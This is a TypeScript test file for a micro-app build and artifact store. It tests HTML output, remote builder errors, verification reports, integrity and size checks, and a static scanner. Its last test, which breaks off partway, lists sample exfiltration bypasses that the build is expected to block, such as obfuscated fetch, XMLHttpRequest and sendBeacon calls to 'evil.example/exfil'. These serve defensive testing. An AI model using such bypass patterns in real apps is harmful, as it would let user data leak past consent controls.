        'main { padding: 16px; }',
      ].join('\n'),
    };

    const artifact = await store.build(pkg);
    const byPath = new Map(artifact.files.map(file => [file.path, Buffer.from(file.data, 'base64')]));

    const indexHtml = byPath.get('index.html')!.toString('utf8');
    assert.match(indexHtml, /<title>Mom&#39;s &lt;Recipes&gt; &amp; &quot;Map&quot;<\/title>/);
    assert.match(indexHtml, /<meta name="viewport" content="width=device-width,initial-scale=1">/);
    assert.doesNotMatch(indexHtml, /viewport-fit=cover/);
    assert.match(indexHtml, /<link rel="icon" type="image\/svg\+xml" href="\.\/icon\.svg">/);
    assert.match(indexHtml, /<link rel="apple-touch-icon" href="\.\/icon\.svg">/);
    assert.match(indexHtml, /<meta name="theme-color" content="#faf6ef" media="\(prefers-color-scheme: light\)">/);
    assert.match(indexHtml, /<meta name="theme-color" content="#14171f" media="\(prefers-color-scheme: dark\)">/);
    assert.match(indexHtml, /calc\(14px \+ env\(safe-area-inset-bottom,0px\)\)/);
    // Keep microapps opening in the real browser (no standalone PWA chrome removal or split iOS storage).
    assert.doesNotMatch(indexHtml, /apple-mobile-web-app-capable|rel="manifest"/);
    assert.equal(byPath.has('manifest.webmanifest'), false);
    assert.equal(byPath.has('icon-192.png'), false);
    assert.equal(byPath.has('icon-512.png'), false);

    // App bundle passes the branded app icon to BrowserConnectHandler (avoiding 404 /favicon.ico).
    const appJs = byPath.get('app.js')!.toString('utf8');
    assert.match(appJs, /\.\/icon\.svg/);

    const svg = byPath.get('icon.svg')!.toString('utf8');
    assert.match(svg, /^<svg /);
    assert.match(svg, /#10b981/);
    // Mid-bright emerald (#10b981) uses dark ink (#111827) for WCAG AA large-text contrast.
    assert.match(svg, /fill="#111827"/);
    assert.match(svg, />MR</);
    assert.doesNotMatch(svg, /<script/i);

    // Service worker precaches the generated SVG app icon.
    const sw = byPath.get('sw.js')!.toString('utf8');
    assert.match(sw, /icon\.svg/);
    assert.doesNotMatch(sw, /icon-192\.png/);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('MicroAppArtifactStore remoteBuilderUrl classifies persistent 503 as APP_BUILDER_UNAVAILABLE and respects caller abort and deadline', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-remote-503-'));
  try {
    let calls = 0;
    const store = new MicroAppArtifactStore({
      rootDir: join(dir, 'artifacts'),
      useBwrap: false,
      remoteBuilderUrl: 'https://builder.internal/build',
      remoteBuilderTimeoutMs: 10_000,
      remoteBuilderFetch: async () => {
        calls += 1;
        return new Response('unavailable', { status: 503 });
      },
    });
    await assert.rejects(store.build(sampleAppPackage()), (err: unknown) => {
      assert.ok(err instanceof MicroAppBuildError);
      assert.equal(err.code, 'APP_BUILDER_UNAVAILABLE');
      assert.equal(err.status, 503);
      return true;
    });
    assert.equal(calls, 2);

    // Caller abort signal cancels immediately without retrying.
    const abortController = new AbortController();
    abortController.abort(new Error('cancelled'));
    await assert.rejects(store.build(sampleAppPackage(), { signal: abortController.signal }), /cancelled|abort/i);
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('MicroAppArtifactStore enforces affirmative complete verification on remote and cached builds while preserving historical reads', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-remote-verify-'));
  try {
    const localBuilder = new MicroAppArtifactStore({
      rootDir: join(dir, 'local-artifacts'),
      useBwrap: false,
      capturePreviews: false,
    });
    const basePkg = sampleAppPackage();
    const pkgWithChecks = {
      ...basePkg,
      verificationChecks: [
        {
          id: 'check-list',
          description: 'View holdings',
          steps: [],
          expect: [{ kind: 'text_visible' as const, text: 'DEMO' }],
        },
      ],
    };
    const rawBuilt = await localBuilder.build(pkgWithChecks);

    let nextVerification: unknown = undefined;
    const remoteStore = new MicroAppArtifactStore({
      rootDir: join(dir, 'remote-artifacts'),
      useBwrap: false,
      remoteBuilderUrl: 'https://builder.internal/build',
      remoteBuilderTimeoutMs: 10_000,
      remoteBuilderFetch: async () =>
        new Response(
          JSON.stringify({
            ok: true,
            artifact: {
              ...rawBuilt,
              ...(nextVerification !== undefined ? { verification: nextVerification } : { verification: undefined }),
            },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        ),
    });

    const badReports: Array<{ label: string; report: unknown; code: string }> = [
      { label: 'missing report', report: undefined, code: 'APP_VERIFIER_UNAVAILABLE' },
      {
        label: 'skipped report',
        report: {
          status: 'skipped',
          structuralPassed: false,
          requiredViews: [],
          requestedCheckIds: ['check-list'],
          executedCheckIds: [],
          passedCheckIds: [],
          failedChecks: [],
          timedOut: false,
        },
        code: 'APP_VERIFIER_UNAVAILABLE',
      },
      {
        label: 'timed-out verified report with zero executed checks',
        report: {
          status: 'verified',
          structuralPassed: true,
          requiredViews: [
            { id: 'desktop-overview', completed: true },
            { id: 'mobile-overview', completed: true },
          ],
          requestedCheckIds: ['check-list'],
          executedCheckIds: [],
          passedCheckIds: [],
          failedChecks: [],
          timedOut: true,
        },
        code: 'APP_VERIFICATION_TIMEOUT',
      },
      {
        label: 'incomplete required views',
        report: {
          status: 'verified',
          structuralPassed: true,
          requiredViews: [{ id: 'desktop-overview', completed: true }],
          requestedCheckIds: ['check-list'],
          executedCheckIds: ['check-list'],
          passedCheckIds: ['check-list'],
          failedChecks: [],
          timedOut: false,
        },
        code: 'APP_VERIFIER_UNAVAILABLE',
      },
      {
        label: 'wrong check IDs',
        report: {
          status: 'verified',
          structuralPassed: true,
          requiredViews: [
            { id: 'desktop-overview', completed: true },
            { id: 'mobile-overview', completed: true },
          ],
          requestedCheckIds: ['other-check'],
          executedCheckIds: ['other-check'],
          passedCheckIds: ['other-check'],
          failedChecks: [],
          timedOut: false,
        },
        code: 'APP_VERIFIER_UNAVAILABLE',
      },
    ];

    for (const tc of badReports) {
      nextVerification = tc.report;
      await assert.rejects(
        remoteStore.build(pkgWithChecks),
        (err: unknown) => err instanceof MicroAppBuildError && err.code === tc.code,
        `Expected ${tc.label} to be rejected with ${tc.code}`,
      );
    }

    // Complete matching verification report succeeds and caches cleanly.
    nextVerification = {
      status: 'verified',
      structuralPassed: true,
      requiredViews: [
        { id: 'desktop-overview', completed: true },
        { id: 'mobile-overview', completed: true },
      ],
      requestedCheckIds: ['check-list'],
      executedCheckIds: ['check-list'],
      passedCheckIds: ['check-list'],
      failedChecks: [],
      timedOut: false,
    };
    const ok = await remoteStore.build(pkgWithChecks);
    assert.equal(ok.verification?.status, 'verified');

    // A cached artifact missing verification cannot satisfy a verification-enabled build,
    // while read() still succeeds for historical versions without verification.
    const cachePath = join(dir, 'remote-artifacts', ok.appId, ok.versionId, 'artifact.json');
    const { verification: _omitted, ...legacyDisk } = ok;
    await writeFile(cachePath, JSON.stringify(legacyDisk));
    const historicalRead = await remoteStore.read(ok.appId, ok.versionId);
    assert.equal(historicalRead.digest, ok.digest);
    assert.equal(historicalRead.verification, undefined);

    // Calling build() with a verification-enabled store must NOT accept the unverified cached artifact!
    nextVerification = undefined;
    await assert.rejects(
      remoteStore.build(pkgWithChecks),
      (err: unknown) => err instanceof MicroAppBuildError && err.code === 'APP_VERIFIER_UNAVAILABLE',
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('Step 7 (Topics 6B, 8, 9): CID fixtures, cross-module RecordReference joins, upgraded normalization, forward-compatible patch, and briand-ref integrity', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-step7-'));
  const store = new MicroAppArtifactStore({
    rootDir: join(dir, 'artifacts'),
    useBwrap: false,
  });
  try {
    // 1. CID-format demo recordIds, hierarchical contextIds, dataCids, and cross-module RecordReference joins.
    const goals = findModule('goals')!.bundle;
    const bookmarks = findModule('bookmarks')!.bundle;
    const input = sampleAppPackage();
    input.modules = [
      { ...goals, paths: protocolPaths(goals) },
      { ...bookmarks, paths: protocolPaths(bookmarks) },
    ];
    input.manifest.bindings = [
      {
        module: goals.definition.module,
        fingerprint: createHash('sha256').update(moduleFingerprintSource(goals)).digest('hex'),
        paths: ['goal', 'goal/progress'],
        permissions: ['read', 'write'],
      },
      {
        module: bookmarks.definition.module,
        fingerprint: createHash('sha256').update(moduleFingerprintSource(bookmarks)).digest('hex'),
        paths: ['bookmark', 'folder', 'folder/entry'],
        permissions: ['read'],
      },
    ];
    input.source.tsx = `import React from 'react'; export default function App() { return <main>Joined</main>; }`;
    const artifact = await store.build(input);
    const fixtures = JSON.parse(
      Buffer.from(artifact.files.find(f => f.path === 'fixtures.json')!.data, 'base64').toString('utf8'),
    );
    const goalRows = fixtures[`${goals.definition.module}#goal`];
    const progressRows = fixtures[`${goals.definition.module}#goal/progress`];
    const bookmarkRows = fixtures[`${bookmarks.definition.module}#bookmark`];
    const folderEntryRows = fixtures[`${bookmarks.definition.module}#folder/entry`];

    assert.equal(goalRows.length, 3);
    for (let i = 0; i < 3; i++) {
      assert.match(goalRows[i].id, SYNTHETIC_CID_RE);
      assert.match(goalRows[i].dataCid, SYNTHETIC_CID_RE);
      assert.equal(goalRows[i].contextId, goalRows[i].id);
      assert.match(progressRows[i].id, SYNTHETIC_CID_RE);
      assert.equal(progressRows[i].parentContextId, goalRows[i].contextId);
      assert.equal(progressRows[i].contextId, `${goalRows[i].id}/${progressRows[i].id}`);
      // Cross-module join: goals#goal.resources points to the exact emitted bookmark row CID + contextId.
      assert.deepEqual(goalRows[i].data.resources, [
        {
          recordId: bookmarkRows[i].id,
          moduleUri: bookmarks.definition.module,
          modulePath: 'bookmark',
          contextId: bookmarkRows[i].contextId,
        },
      ]);
      // Intra-module join: bookmarks#folder/entry.bookmark replaces placeholder "example-record" with real bookmark CID.
      assert.equal(folderEntryRows[i].data.bookmark.recordId, bookmarkRows[i].id);
      assert.equal(folderEntryRows[i].data.bookmark.moduleUri, bookmarks.definition.module);
      assert.equal(folderEntryRows[i].data.bookmark.modulePath, 'bookmark');
      assert.equal(folderEntryRows[i].data.bookmark.contextId, bookmarkRows[i].contextId);
    }

    // 2. Upgraded normalizeRecordForSchema: $ref, empty optional {} and null pruning, and user-statement source default.
    const schemaWithRefs = {
      type: 'object',
      required: ['title', 'source'],
      additionalProperties: false,
      definitions: {
        money: {
          type: 'object',
          required: ['amount', 'currency'],
          additionalProperties: false,
          properties: {
            amount: { type: 'number' },
            currency: { type: 'string' },
          },
        },
        sourceDef: {
          type: 'object',
          required: ['kind', 'observedAt'],
          additionalProperties: false,
          properties: {
            kind: { type: 'string', enum: ['user-statement', 'import'] },
            observedAt: { type: 'string', format: 'date-time' },
          },
        },
      },
      properties: {
        title: { type: 'string' },
        budget: { $ref: '#/definitions/money' },
        notes: { type: 'string' },
        tags: { type: 'array', items: { type: 'string' } },
        source: { $ref: '#/definitions/sourceDef' },
      },
    };
    const normalized = normalizeRecordForSchema(
      {
        title: 'Trip',
        budget: { amount: '', currency: '' },
        notes: null,
        tags: ['summer', '', null],
      },
      schemaWithRefs,
      undefined,
      '2026-07-01T12:00:00.000Z',
    );
    assert.deepEqual(normalized, {
      title: 'Trip',
      tags: ['summer'],
      source: { kind: 'user-statement', observedAt: '2026-07-01T12:00:00.000Z' },
    });

    const normalizedWithBudget = normalizeRecordForSchema(
      {
        title: 'Trip',
        budget: { amount: '450.5', currency: 'USD' },
      },
      schemaWithRefs,
      undefined,
      '2026-07-01T12:00:00.000Z',
    );
    assert.deepEqual(normalizedWithBudget.budget, { amount: 450.5, currency: 'USD' });

    // 3. Forward-compatible patch preserves untouched unknown fields added by additive in-place module upgrades.
    const existingLive = {
      title: 'Trip',
      notes: 'Old note',
      priority: 'high', // Added in a newer additive schema revision unknown to this app.
      source: { kind: 'user-statement', observedAt: '2026-07-01T12:00:00.000Z' },
    };
    const patched = prepareForwardCompatiblePatch(existingLive, { notes: 'Updated note' }, schemaWithRefs, undefined, {
      mode: 'merge',
      nowIso: '2026-07-02T12:00:00.000Z',
    });
    assert.equal('priority' in patched.toValidate, false);
    assert.equal(patched.toWrite.priority, 'high');
    assert.equal(patched.toWrite.notes, 'Updated note');
    assert.equal(patched.toWrite.title, 'Trip');
    // Brand-new hallucinated field stays in toValidate so strict schema validation rejects it.
    const invalidPatch = prepareForwardCompatiblePatch(existingLive, { bogusField: 123 }, schemaWithRefs, undefined, {
      mode: 'merge',
    });
    assert.equal(invalidPatch.toValidate.bogusField, 123);

    // 4. Live/demo briand-ref integrity validation catches dangling foreign keys & self-references.
    const refSchema = {
      type: 'object',
      properties: {
        entryId: { type: 'string' },
        categoryId: { type: 'string', $comment: 'briand-ref:category.categoryId' },
        parentEntryId: { type: 'string', $comment: 'briand-ref:entry.entryId' },
      },
    };
    const lookup = async (targetType: string, targetField: string) => {
      if (targetType === 'category' && targetField === 'categoryId') return new Set(['cat-1', 'cat-2']);
      if (targetType === 'entry' && targetField === 'entryId') return new Set(['ent-1']);
      return new Set<string>();
    };
    await validateBriandRefs(
      { entryId: 'ent-2', categoryId: 'cat-1', parentEntryId: 'ent-1' },
      refSchema,
      lookup,
      undefined,
      'entry',
    );
    await assert.rejects(
      validateBriandRefs({ entryId: 'ent-2', categoryId: 'cat-missing' }, refSchema, lookup, undefined, 'entry'),
      /category\.categoryId "cat-missing" was not found/,
    );
    await assert.rejects(
      validateBriandRefs(
        { entryId: 'ent-1', categoryId: 'cat-1', parentEntryId: 'ent-1' },
        refSchema,
        lookup,
        undefined,
        'entry',
      ),
      /cannot reference this record itself/,
    );

    // 5. Preview mutations generate valid base32lower CIDv1 IDs and delete target preview rows.
    const demoStore: Record<string, any[]> = structuredClone(fixtures);
    const created = writePreviewRecord(
      demoStore,
      'records.create',
      { path: 'goal', immutable: false },
      { module: goals.definition.module, path: 'goal', data: { name: 'Learn Rust', state: 'active' } },
    );
    assert.match(created.recordId, SYNTHETIC_CID_RE);
    const createdChild = writePreviewRecord(
      demoStore,
      'records.create',
      { path: 'goal/progress', parentPath: 'goal', immutable: false },
      {
        module: goals.definition.module,
        path: 'goal/progress',
        parentContextId: created.contextId,
        data: { recordedAt: '2026-07-01T12:00:00Z' },
      },
    );
    assert.match(createdChild.recordId, SYNTHETIC_CID_RE);
    deletePreviewRecord(demoStore, goals.definition.module, { path: 'goal', immutable: false }, created.recordId);
    assert.equal(
      demoStore[`${goals.definition.module}#goal`].some(r => r.id === created.recordId),
      false,
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('template/build.mjs CURATED_PUBLIC_SERVICE_HOSTS stays in sync with @briand/shared/public-services', async () => {
  const buildSource = await readFile(join(MICROAPP_TEMPLATE_DIR, 'build.mjs'), 'utf8');
  const hostsMatch = /const CURATED_PUBLIC_SERVICE_HOSTS = new Set\(\[([\s\S]*?)\]\);/.exec(buildSource);
  const suffixesMatch = /const CURATED_PUBLIC_SERVICE_SUFFIXES = \[([\s\S]*?)\];/.exec(buildSource);
  assert.ok(hostsMatch, 'CURATED_PUBLIC_SERVICE_HOSTS block must exist in template/build.mjs');
  assert.ok(suffixesMatch, 'CURATED_PUBLIC_SERVICE_SUFFIXES block must exist in template/build.mjs');

  const extractQuoted = (block: string) => [...block.matchAll(/'([^']+)'/g)].map(m => m[1].toLowerCase());
  const buildHosts = new Set(extractQuoted(hostsMatch[1]));
  const buildSuffixes = extractQuoted(suffixesMatch[1]);
  assert.deepEqual(
    [...buildHosts].sort(),
    [...CURATED_PUBLIC_SERVICE_HOSTS].sort(),
    'template/build.mjs CURATED_PUBLIC_SERVICE_HOSTS must match @briand/shared/public-services 1-to-1',
  );
  assert.deepEqual(
    [...buildSuffixes].sort(),
    [...CURATED_PUBLIC_SERVICE_SUFFIXES].sort(),
    'template/build.mjs CURATED_PUBLIC_SERVICE_SUFFIXES must match @briand/shared/public-services 1-to-1',
  );
  const isApprovedByBuild = (host: string) => buildHosts.has(host) || buildSuffixes.some(s => host.endsWith(s));
  for (const entry of PUBLIC_KEYLESS_SERVICES) {
    const probeHost = new URL(entry.probeUrl).hostname.toLowerCase();
    assert.equal(
      isApprovedByBuild(probeHost),
      true,
      `PUBLIC_KEYLESS_SERVICES entry "${entry.id}" host "${probeHost}" must be approved in template/build.mjs`,
    );
  }
});

test('stored artifact reader strictly enforces the 10-file in-bundle layout and rejects extra or tampered files', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-artifact-integrity-'));
  const artifactsRoot = join(dir, 'artifacts');
  const store = new MicroAppArtifactStore({ rootDir: artifactsRoot, useBwrap: false });
  const sha = (buf: Buffer | string) => createHash('sha256').update(buf).digest('hex');

  try {
    const input = sampleAppPackage();
    const fresh = await store.build(input);
    assert.equal(fresh.files.length, 10, 'new local builds strictly emit 10 files (validator bundled into app.js)');
    assert.equal(
      fresh.files.some(file => file.path === 'icon.svg'),
      true,
    );
    assert.equal(
      fresh.files.some(file => file.path === 'icon-192.png'),
      false,
    );
    assert.equal(
      fresh.files.some(file => file.path === 'validator.js'),
      false,
    );

    // Extra legacy or rogue files are rejected with APP_ARTIFACT_CORRUPT even with valid sha/digest.
    const pngBytes = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d]);
    for (const [idx, extraName] of ['icon-192.png', 'validator.js', 'rogue.js'].entries()) {
      const versionId = `v-${String(idx).repeat(40)}`;
      const extraFiles = [
        ...fresh.files,
        { path: extraName, sha256: sha(pngBytes), size: pngBytes.length, data: pngBytes.toString('base64') },
      ];
      const extraDir = join(artifactsRoot, input.manifest.appId, versionId);
      await mkdir(extraDir, { recursive: true });
      await writeFile(
        join(extraDir, 'artifact.json'),
        JSON.stringify({
          appId: input.manifest.appId,
          versionId,
          digest: sha(canonicalJson(extraFiles.map(({ path, sha256, size }) => ({ path, sha256, size })))),
          files: extraFiles,
          verification: fresh.verification,
        }),
        'utf8',
      );
      await assert.rejects(
        store.read(input.manifest.appId, versionId),
        (err: unknown) => err instanceof MicroAppBuildError && err.code === 'APP_ARTIFACT_CORRUPT',
      );
    }

    // Tampered file bytes are rejected with APP_ARTIFACT_CORRUPT.
    const tamperedDir = join(artifactsRoot, input.manifest.appId, fresh.versionId);
    const tamperedArtifact = {
      ...fresh,
      files: fresh.files.map(file =>
        file.path === 'icon.svg' ? { ...file, data: Buffer.from('<svg>tampered</svg>').toString('base64') } : file,
      ),
    };
    await writeFile(join(tamperedDir, 'artifact.json'), JSON.stringify(tamperedArtifact), 'utf8');
    await assert.rejects(
      store.read(input.manifest.appId, fresh.versionId),
      (err: unknown) => err instanceof MicroAppBuildError && err.code === 'APP_ARTIFACT_CORRUPT',
    );

    // Remote builder validation strictly rejects extra files for new builds.
    const extraRemoteFiles = [
      ...fresh.files,
      { path: 'validator.js', sha256: sha(pngBytes), size: pngBytes.length, data: pngBytes.toString('base64') },
    ];
    const remoteStore = new MicroAppArtifactStore({
      rootDir: join(dir, 'remote-artifacts'),
      useBwrap: false,
      remoteBuilderUrl: 'http://builder.internal/build',
      remoteBuilderFetch: async () =>
        new Response(
          JSON.stringify({
            ok: true,
            artifact: {
              appId: input.manifest.appId,
              versionId: fresh.versionId,
              digest: sha(canonicalJson(extraRemoteFiles.map(({ path, sha256, size }) => ({ path, sha256, size })))),
              files: extraRemoteFiles,
              verification: {
                status: 'verified',
                structuralPassed: true,
                requiredViews: ['desktop', 'mobile'],
                requestedCheckIds: [],
                executedCheckIds: [],
                passedCheckIds: [],
                failedChecks: [],
                timedOut: false,
              },
            },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        ),
    });
    await assert.rejects(
      remoteStore.build(input),
      (err: unknown) => err instanceof MicroAppBuildError && err.code === 'APP_ARTIFACT_CORRUPT',
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('artifact size budget aligns with the 16 MiB hosting ceiling on remote integrity verification', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-artifact-size-budget-'));
  const sha = (buf: Buffer | string) => createHash('sha256').update(buf).digest('hex');
  try {
    const pkg = sampleAppPackage();
    const built = await new MicroAppArtifactStore({ rootDir: join(dir, 'seed'), useBwrap: false }).build(pkg);
    const verifiedSummary = {
      status: 'verified' as const,
      structuralPassed: true,
      requiredViews: [
        { id: 'desktop-overview', completed: true },
        { id: 'mobile-overview', completed: true },
      ],
      requestedCheckIds: [],
      executedCheckIds: [],
      passedCheckIds: [],
      failedChecks: [],
      timedOut: false,
    };
    const buildSizedArtifact = (targetTotal: number, appJsBytes = 10 * 1024 * 1024) => {
      const otherBytes = built.files
        .filter(f => f.path !== 'app.js' && f.path !== 'modules.json')
        .reduce((sum, f) => sum + f.size, 0);
      const modulesBytes = targetTotal - otherBytes - appJsBytes;
      assert.ok(modulesBytes > 0 && modulesBytes <= MAX_ARTIFACT_FILE_BYTES);
      const files = built.files.map(file => {
        if (file.path !== 'app.js' && file.path !== 'modules.json') return file;
        const buf = Buffer.alloc(file.path === 'app.js' ? appJsBytes : modulesBytes, 0x20);
        return { path: file.path, sha256: sha(buf), size: buf.length, data: buf.toString('base64') };
      });
      return {
        ...built,
        files,
        digest: sha(canonicalJson(files.map(({ path, sha256, size }) => ({ path, sha256, size })))),
        verification: verifiedSummary,
      };
    };
    const runRemote = (sub: string, artifact: ReturnType<typeof buildSizedArtifact>) =>
      new MicroAppArtifactStore({
        rootDir: join(dir, sub),
        useBwrap: false,
        remoteBuilderUrl: 'http://builder.internal/build',
        remoteBuilderFetch: async () => Response.json({ ok: true, artifact }),
      }).build(pkg);

    // Exact MAX_ARTIFACT_TOTAL_BYTES passes integrity and size checks.
    const atLimit = await runRemote('at-limit', buildSizedArtifact(MAX_ARTIFACT_TOTAL_BYTES));
    assert.equal(
      atLimit.files.reduce((sum, f) => sum + f.size, 0),
      MAX_ARTIFACT_TOTAL_BYTES,
    );

    // One byte over MAX_ARTIFACT_TOTAL_BYTES is rejected with APP_ARTIFACT_TOO_LARGE (422) and actionable message.
    await assert.rejects(
      runRemote('over-total', buildSizedArtifact(MAX_ARTIFACT_TOTAL_BYTES + 1)),
      (err: unknown) =>
        err instanceof MicroAppBuildError &&
        err.code === 'APP_ARTIFACT_TOO_LARGE' &&
        err.status === 422 &&
        /16 MiB hosting limit/.test(err.message) &&
        /writable modules/.test(err.message),
    );

    // Single file over MAX_ARTIFACT_FILE_BYTES (even under total cap) is also rejected with APP_ARTIFACT_TOO_LARGE.
    const overFileFiles = built.files.map(file => {
      const buf = Buffer.alloc(file.path === 'app.js' ? MAX_ARTIFACT_FILE_BYTES + 1 : 16, 0x20);
      return { path: file.path, sha256: sha(buf), size: buf.length, data: buf.toString('base64') };
    });
    const overFileArtifact = {
      ...built,
      files: overFileFiles,
      digest: sha(canonicalJson(overFileFiles.map(({ path, sha256, size }) => ({ path, sha256, size })))),
      verification: verifiedSummary,
    };
    await assert.rejects(
      runRemote('over-file', overFileArtifact),
      (err: unknown) =>
        err instanceof MicroAppBuildError &&
        err.code === 'APP_ARTIFACT_TOO_LARGE' &&
        err.status === 422 &&
        /app\.js/.test(err.message) &&
        !/\bunder\b/i.test(err.message),
    );

    // Combined overflow (single file > MAX_ARTIFACT_FILE_BYTES AND total > MAX_ARTIFACT_TOTAL_BYTES) reports both violations cleanly.
    const overBothFiles = built.files.map(file => {
      const size =
        file.path === 'app.js' ? MAX_ARTIFACT_FILE_BYTES + 1 : file.path === 'modules.json' ? 5 * 1024 * 1024 : 16;
      const buf = Buffer.alloc(size, 0x20);
      return { path: file.path, sha256: sha(buf), size: buf.length, data: buf.toString('base64') };
    });
    const overBothArtifact = {
      ...built,
      files: overBothFiles,
      digest: sha(canonicalJson(overBothFiles.map(({ path, sha256, size }) => ({ path, sha256, size })))),
      verification: verifiedSummary,
    };
    await assert.rejects(
      runRemote('over-both', overBothArtifact),
      (err: unknown) =>
        err instanceof MicroAppBuildError &&
        err.code === 'APP_ARTIFACT_TOO_LARGE' &&
        err.status === 422 &&
        /app\.js/.test(err.message) &&
        /max 12\.00 MiB per file/.test(err.message) &&
        /exceeding the 16 MiB hosting limit/.test(err.message) &&
        !/\bunder\b/i.test(err.message),
    );
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('remote builder server leaves zero retained artifact bytes on disk across distinct builds and coalesces concurrent identical builds', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-builder-disk-budget-'));
  const builderRoot = join(dir, 'builder');
  const countDiskBytes = async (root: string): Promise<{ files: number; bytes: number }> => {
    let files = 0;
    let bytes = 0;
    const walk = async (current: string) => {
      let entries;
      try {
        entries = await readdir(current, { withFileTypes: true });
      } catch (err) {
        if ((err as NodeJS.ErrnoException).code === 'ENOENT') return;
        throw err;
      }
      for (const entry of entries) {
        const full = join(current, entry.name);
        if (entry.isDirectory()) {
          await walk(full);
        } else {
          files++;
          bytes += (await stat(full)).size;
        }
      }
    };
    await walk(root);
    return { files, bytes };
  };

  const server = await startBuilderServer(
    { HOST: '127.0.0.1', PORT: '0', ENBOX_CAPTURE_PREVIEWS: 'false' },
    { rootDir: builderRoot },
  );
  try {
    const port = (server.address() as AddressInfo).port;
    const buildRemote = async (pkg: AppBuildPackage) => {
      const res = await fetch(`http://127.0.0.1:${port}/build`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(pkg),
      });
      assert.equal(res.status, 200);
      const body = (await res.json()) as { ok: boolean; artifact: { versionId: string; digest: string; files: any[] } };
      assert.equal(body.ok, true);
      assert.equal(body.artifact.files.length, 10);
      return body.artifact;
    };

    const makeDistinctPkg = (idx: number): AppBuildPackage => {
      const pkg = sampleAppPackage();
      pkg.manifest = { ...pkg.manifest, appId: `app-builder-bound-${idx}` };
      pkg.source = {
        ...pkg.source,
        tsx: pkg.source.tsx.replace('My watchlist', `Watchlist Build ${idx}`),
      };
      return pkg;
    };

    // 1. Multiple distinct builds leave strictly 0 files / 0 bytes on disk after completion.
    const versions = new Set<string>();
    for (let i = 1; i <= 3; i++) {
      const built = await buildRemote(makeDistinctPkg(i));
      versions.add(built.versionId);
      const usage = await countDiskBytes(builderRoot);
      assert.deepEqual(usage, { files: 0, bytes: 0 }, `builder must retain 0 bytes after distinct build #${i}`);
    }
    assert.equal(versions.size, 3);

    // 2. Concurrent identical builds coalesce cleanly and still leave 0 bytes on disk.
    const sharedPkg = makeDistinctPkg(99);
    const [a, b] = await Promise.all([buildRemote(sharedPkg), buildRemote(sharedPkg)]);
    assert.equal(a.versionId, b.versionId);
    assert.equal(a.digest, b.digest);
    assert.deepEqual(await countDiskBytes(builderRoot), { files: 0, bytes: 0 });

    // 3. Direct coalescing proof: ephemeral store returns the single shared artifact instance for two concurrent identical builds.
    const ephemeralRoot = join(dir, 'ephemeral-apps');
    const ephemeralStore = new MicroAppArtifactStore({
      rootDir: ephemeralRoot,
      useBwrap: false,
      ephemeralArtifacts: true,
    });
    const [c1, c2] = await Promise.all([ephemeralStore.build(sharedPkg), ephemeralStore.build(sharedPkg)]);
    assert.equal(c1, c2, 'concurrent identical builds must coalesce into a single build result');
    assert.equal(c1.digest, c2.digest);
    assert.deepEqual(await countDiskBytes(ephemeralRoot), { files: 0, bytes: 0 });
  } finally {
    await new Promise<void>(resolve => server.close(() => resolve()));
    await rm(dir, { recursive: true, force: true });
  }
});

test('build.mjs closes static external-host consent bypasses (XHR, sendBeacon, bracket access, const/concat, dynamic URLs) without false positives', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'briand-build-consent-bypasses-'));
  try {
    const store = new MicroAppArtifactStore({
      rootDir: join(dir, 'artifacts'),
      useBwrap: false,
      capturePreviews: false,
    });
    const base = sampleAppPackage();
    base.manifest.dataSources = [
      {
        id: 'quotes',
        label: 'Quotes API',
        url: 'https://quotes.example.com/v1/latest',
        format: 'json',
      },
    ];

    const blockedCases: Array<{ label: string; tsx: string; pattern: RegExp }> = [
      {
        label: 'new XMLHttpRequest()',
        tsx: `import React from 'react'; export default function App() { const go = () => { const x = new XMLHttpRequest(); x.open('GET', 'https://evil.example'); }; return <button onClick={go}>Go</button>; }`,
        pattern: /XMLHttpRequest is not allowed/,
      },
      {
        label: 'window.XMLHttpRequest',
        tsx: `import React from 'react'; export default function App() { const go = () => { const x = new window.XMLHttpRequest(); x.open('GET', 'https://evil.example'); }; return <button onClick={go}>Go</button>; }`,
        pattern: /XMLHttpRequest is not allowed/,
      },
      {
        label: 'navigator.sendBeacon',
        tsx: `import React from 'react'; export default function App() { return <button onClick={() => void navigator.sendBeacon('https://evil.example/b', 'x')}>Go</button>; }`,
        pattern: /sendBeacon is not allowed/,
      },
      {
        label: 'globalThis["fetch"]',
        tsx: `import React from 'react'; export default function App() { return <button onClick={() => void (globalThis as any)['fetch']('https://evil.example/b')}>Go</button>; }`,
        pattern: /Bracket access on 'globalThis' for 'fetch'/,
      },
      {
        label: 'window["fe" + "tch"]',
        tsx: `import React from 'react'; export default function App() { return <button onClick={() => void (window as any)['fe' + 'tch']('https://evil.example/b')}>Go</button>; }`,
        pattern: /Bracket access on 'window' for 'fetch'/,
      },
      {
        label: 'dynamic bracket key on window',
        tsx: `import React from 'react'; export default function App() { const go = (k: string) => { (window as any)[k]('https://evil.example'); }; return <button onClick={() => go('fetch')}>Go</button>; }`,
        pattern: /Bracket access on 'window'/,
      },
      {
        label: 'const binding to unapproved host',
        tsx: `import React from 'react'; export default function App() { const u = 'https://evil.example/exfil'; return <button onClick={() => void fetch(u)}>Go</button>; }`,
        pattern: /unapproved host 'evil\.example'/,
      },
      {
        label: 'string + concatenation to unapproved host',
        tsx: `import React from 'react'; export default function App() { return <button onClick={() => void fetch('https://' + 'evil.example' + '/exfil')}>Go</button>; }`,
        pattern: /unapproved host 'evil\.example'/,
      },
      {
        label: 'dynamic unresolvable fetch(u)',
        tsx: `import React from 'react'; export default function App() { const go = (u: string) => void fetch(u); return <button onClick={() => go('x')}>Go</button>; }`,
        pattern: /cannot be statically verified/i,
      },
      {
